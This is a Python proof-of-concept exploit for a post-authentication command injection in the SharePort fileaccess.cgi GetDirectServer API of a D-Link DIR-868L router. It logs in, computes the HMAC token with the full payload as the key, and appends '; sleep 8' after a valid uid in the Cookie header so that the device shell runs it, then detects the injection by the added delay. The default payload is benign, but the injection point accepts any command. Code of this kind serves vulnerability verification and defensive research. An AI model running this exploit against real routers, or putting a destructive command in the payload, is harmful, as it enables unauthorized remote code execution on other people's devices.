#!/usr/bin/env python3
"""GetDirectServer uid-cookie command-injection PoC (default, benign)

Target: D-Link DIR-868L hardware revision B1, firmware 2.05WWB02.
Post-auth: the API requires a valid SharePort (fileaccess) session.

Chain:
  1. The GetDirectServer handler (FUN_0001431c in /htdocs/fileaccess.cgi)
     copies the entire Cookie value after the "uid=" prefix into a
     per-request record with strcpy, with no character filtering.
  2. Two code paths interpolate that string into shell command lines and
     call system(): FUN_0001a36c ("xmldbc ... -V S_ID=<cookie> &") and
     FUN_0000d624 ("upnpc ... -c <cookie> ..."). Neither quotes or escapes
     the value.
  3. The session gate (FUN_0000a40c) truncates the uid at ';', space or
     '&', so a cookie of the form "uid=<valid>; <command>" passes session
     validation. The per-request token check (FUN_0001656c) uses the FULL
     cookie value as the HMAC-MD5 key, so the token must be computed with
     the complete payload string as the key. The two truncation rules
     disagree, which lets a valid session and an injected command coexist
     in one request.
  4. Execution is guarded by a WAN-IP check: the handler validates the
     record's wanip field with inet_pton before building the commands. On
     a device with SharePort Web Access enabled and a live WAN connection,
     the WEBACCESS service populates wanip automatically.

Default demonstration: the injected command is "sleep 8". The probe
measures the request latency of a clean control request and of the
injected request. The handler's own pipeline returns a clean request after
about 6 seconds; the injected sleep adds its duration on top, so the total
response time is approximately baseline + sleep. The verdict compares the
increment over the clean baseline. No file is written, no configuration is
changed, no shell listener and no persistence.

Environment: FA_HOST (required), FA_PORT (default 8181), FA_USER (default
admin), FA_PASSWORD (default empty; used as the HMAC key of the login
digest). The WAN-IP guard must be satisfied (see README).

Exit codes: 0 = [VULNERABLE], 1 = [NOT VULNERABLE], 2 = [INCONCLUSIVE].
"""

import hashlib
import hmac
import os
import random
import string
import sys
import time

import requests

HOST = os.environ.get("FA_HOST", "")
PORT = os.environ.get("FA_PORT", "8181")
USER = os.environ.get("FA_USER", "admin")
PASSWORD = os.environ.get("FA_PASSWORD", "")

INJECTED_DELAY = 8       # seconds the injected command sleeps
CONTROL_ROUNDS = 2       # clean requests measured before the injected one
LATENCY_DELTA = 3.0      # injected request must exceed the control by this
REQUEST_GAP = 2
TIMEOUT = 30
RAN_CHARS = string.ascii_letters + string.digits

BASE = f"http://{HOST}:{PORT}" if HOST else ""
SESSION = requests.Session()
SESSION.trust_env = False
SESSION.cookies.clear()

EXIT_VULNERABLE = 0
EXIT_NOT_VULNERABLE = 1
EXIT_INCONCLUSIVE = 2


class Inconclusive(Exception):
    """The test could not reach a valid vulnerability conclusion."""


def hmac_md5(key, message):
    return hmac.new(
        key.encode("latin-1"), message.encode("latin-1"), hashlib.md5
    ).hexdigest()


def rand32():
    pick = random.SystemRandom().choice
    return "".join(pick(RAN_CHARS) for _ in range(32))


def stamp():
    return int(time.time() * 1000)


def parse_json(response):
    try:
        return response.json()
    except ValueError as error:
        raise Inconclusive(
            f"non-JSON response (HTTP {response.status_code})"
        ) from error


def login():
    if not HOST:
        raise Inconclusive("FA_HOST is not set (see README)")
    try:
        response = SESSION.get(
            f"{BASE}/dws/api/Login?{stamp()}", timeout=TIMEOUT)
    except requests.RequestException as error:
        raise Inconclusive(f"transport error during login: {error}") from error
    info = parse_json(response)
    uid = info.get("uid")
    challenge = info.get("challenge")
    if not uid or not challenge:
        raise Inconclusive("login challenge missing uid or challenge")
    digest = hmac_md5(PASSWORD, USER + challenge)
    time.sleep(REQUEST_GAP)
    try:
        response = SESSION.post(
            f"{BASE}/dws/api/Login?{stamp()}",
            data={"id": USER, "password": digest},
            headers={"Cookie": f"uid={uid}"},
            timeout=TIMEOUT,
        )
    except requests.RequestException as error:
        raise Inconclusive(f"transport error during login: {error}") from error
    info = parse_json(response)
    if info.get("status") != "ok":
        raise Inconclusive(
            "login rejected; check FA_USER / FA_PASSWORD and "
            "login_antihacker state")
    return uid


def getdirect(uid_key, cookie_value):
    """GET GetDirectServer; token = HMAC-MD5(cookie_value, URI + rand32).

    The token check uses the FULL cookie value as the HMAC key, so the
    key passed here must be exactly the cookie payload after "uid=".
    """
    query = (f"/dws/api/GetDirectServer?id={USER}&name=pc"
             f"&clientip=1.2.3.4&ds_port=80&ds_ssl=0&dummy={stamp()}")
    ran = rand32()
    tok = ran + hmac_md5(uid_key, query + ran)
    started = time.monotonic()
    try:
        response = SESSION.get(
            BASE + query + "&tok=" + tok,
            headers={"Cookie": f"uid={cookie_value}"},
            timeout=TIMEOUT + INJECTED_DELAY,
        )
    except requests.RequestException as error:
        raise Inconclusive(f"transport error: {error}") from error
    elapsed = time.monotonic() - started
    return response, elapsed


def main():
    try:
        uid = login()
        print("[+] fileaccess login ok (session material not displayed)")

        latencies = []
        for _ in range(CONTROL_ROUNDS):
            time.sleep(REQUEST_GAP)
            _, elapsed = getdirect(uid, uid)
            latencies.append(elapsed)
        control = min(latencies)
        print(f"[*] control request latency: "
              f"{', '.join(f'{x:.1f}s' for x in latencies)} "
              f"(baseline {control:.1f}s)")

        time.sleep(REQUEST_GAP)
        payload = f"{uid}; sleep {INJECTED_DELAY}"
        response, elapsed = getdirect(payload, payload)
        info = parse_json(response)
        print(f"[*] injected request: HTTP {response.status_code}, "
              f"latency {elapsed:.1f}s, status={info.get('status')}")

        if elapsed < control + LATENCY_DELTA:
            print("[NOT VULNERABLE] the injected request was not delayed "
                  "by the shell command")
            return EXIT_NOT_VULNERABLE

        print("[VULNERABLE] the cookie payload after the session uid was "
              f"executed by a shell on the device (request delayed by "
              f"{elapsed - control:.1f}s)")
        return EXIT_VULNERABLE
    except Inconclusive as error:
        print(f"[INCONCLUSIVE] {error}")
        return EXIT_INCONCLUSIVE
    finally:
        # Nothing is written or configured by the default path; the sleep
        # command leaves no state behind, so there is nothing to clean up.
        pass


if __name__ == "__main__":
    code = main()
    print(f"exit code: {code}")
    sys.exit(code)
